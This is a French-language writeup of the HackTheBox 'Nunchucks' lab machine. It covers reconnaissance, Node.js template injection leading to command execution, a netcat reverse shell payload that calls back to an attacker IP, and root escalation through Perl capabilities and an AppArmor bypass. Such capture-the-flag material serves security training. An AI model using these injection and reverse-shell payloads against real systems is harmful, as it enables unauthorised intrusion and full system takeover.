---
description: >-
  Nunchucks HackTheBox Easy Linux machine writeup covering NodeJS SSTI (Server Side Template Injection) and AppArmor Profile Bypass (privilege escalation), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Nunchucks HackTheBox Writeup
{% hint style="warning" %}
**Skills:**

* NodeJS SSTI (Server Side Template Injection)
* AppArmor Profile Bypass (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (714).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (715).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :** Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap :

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.122 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (716).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractport :** Utilisation de la fonction extractport pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (717).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :** Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80,443 10.10.11.122 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (718).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/image (713).png" alt="" width="563"><figcaption></figcaption></figure>

### Port 443 - HTTPS

<figure><img src="../../../.gitbook/assets/image (2868).png" alt=""><figcaption></figcaption></figure>

Nous trouvons un panneau de connexion, mais aucun identifiant connu.

<figure><img src="../../../.gitbook/assets/image (690).png" alt="" width="563"><figcaption></figcaption></figure>

### Fuzzing des VHosts - Gobuster

Nous effectuons un **fuzzing** des sous-domaines pour identifier d'éventuels services cachés :

```bash
gobuster vhost -u https://nunchucks.htb/ --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100 -k
```

<figure><img src="../../../.gitbook/assets/image (691).png" alt=""><figcaption></figcaption></figure>

Nous trouvons le sous-domaine **store.nunchucks.htb**.

<figure><img src="../../../.gitbook/assets/image (692).png" alt=""><figcaption></figcaption></figure>

## Vulnerability SSTI (Node.js)

Nous remarquons une fonctionnalité permettant d'entrer un email pour s'abonner à une newsletter. La réponse du serveur affiche directement notre entrée, ce qui suggère une possible **Server-Side Template Injection (SSTI)**.

<figure><img src="../../../.gitbook/assets/image (693).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (694).png" alt=""><figcaption></figcaption></figure>

#### Test de la vulnérabilité

Nous interceptons la requête avec **Burp Suite** et testons une SSTI classique :

<figure><img src="../../../.gitbook/assets/image (695).png" alt=""><figcaption></figcaption></figure>

```json
{{9*9}}
```

Si la réponse affiche `81`, alors l'application est vulnérable, ce qui est le cas ici.

<figure><img src="../../../.gitbook/assets/image (696).png" alt=""><figcaption></figcaption></figure>

### Lecture de `/etc/passwd`

Nous utilisons le payload suivant pour afficher le contenu de `/etc/passwd` :

{% code overflow="wrap" %}
```python
{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('tail /etc/passwd')\"))}}
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (697).png" alt=""><figcaption></figcaption></figure>

#### Récupération de l'utilisateur courant

{% code overflow="wrap" %}
```python
{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('whoami')\")()}}
```
{% endcode %}

Nous obtenons `david`.

<figure><img src="../../../.gitbook/assets/image (698).png" alt=""><figcaption></figcaption></figure>

### Reverse Shell via SSTI (Node.js)

Démarrage de l'écoute sur le port **4444** :

```bash
nc -nlvp 4444
```

Envoi du payload de reverse shell :

{% code overflow="wrap" %}
```python
{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.28 4444 >/tmp/f')\")()}}
```
{% endcode %}

Accès à la machine cible

<figure><img src="../../../.gitbook/assets/image (699).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt

<figure><img src="../../../.gitbook/assets/image (700).png" alt="" width="517"><figcaption></figcaption></figure>

#### Traitement de la terminal

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## Privilege EscalationS

### Exploitation des **Capabilities** sur Perl

{% embed url="https://gtfobins.github.io/gtfobins/perl/#capabilities" %}

Nous listons les **capabilities** disponibles :

```bash
getcap -r / 2>/dev/null
```

Nous remarquons que `perl` dispose de permissions particulières.

<figure><img src="../../../.gitbook/assets/image (705).png" alt=""><figcaption></figcaption></figure>

**Exécution d'une commande en tant que root**

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "whoami";'
```

Nous obtenons **root**.

<figure><img src="../../../.gitbook/assets/image (706).png" alt=""><figcaption></figcaption></figure>

### contournement d'AppArmor

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash -p";'
```

<figure><img src="../../../.gitbook/assets/image (707).png" alt=""><figcaption></figcaption></figure>

Un binaire `/usr/bin/perl` est restreint par **AppArmor**

<figure><img src="../../../.gitbook/assets/image (708).png" alt=""><figcaption></figcaption></figure>

Nous exploitons un [bug ](https://bugs.launchpad.net/zope3/+bug/191143)connu d'AppArmor pour contourner la restriction en créant un script :

```basic
#!/usr/bin/perl
use POSIX qw(setuid);
POSIX::setuid(0);
exec "/bin/bash";
```

<figure><img src="../../../.gitbook/assets/image (710).png" alt=""><figcaption></figcaption></figure>

### Flaf root.txt :)

<figure><img src="../../../.gitbook/assets/image (711).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (712).png" alt="" width="525"><figcaption></figcaption></figure>
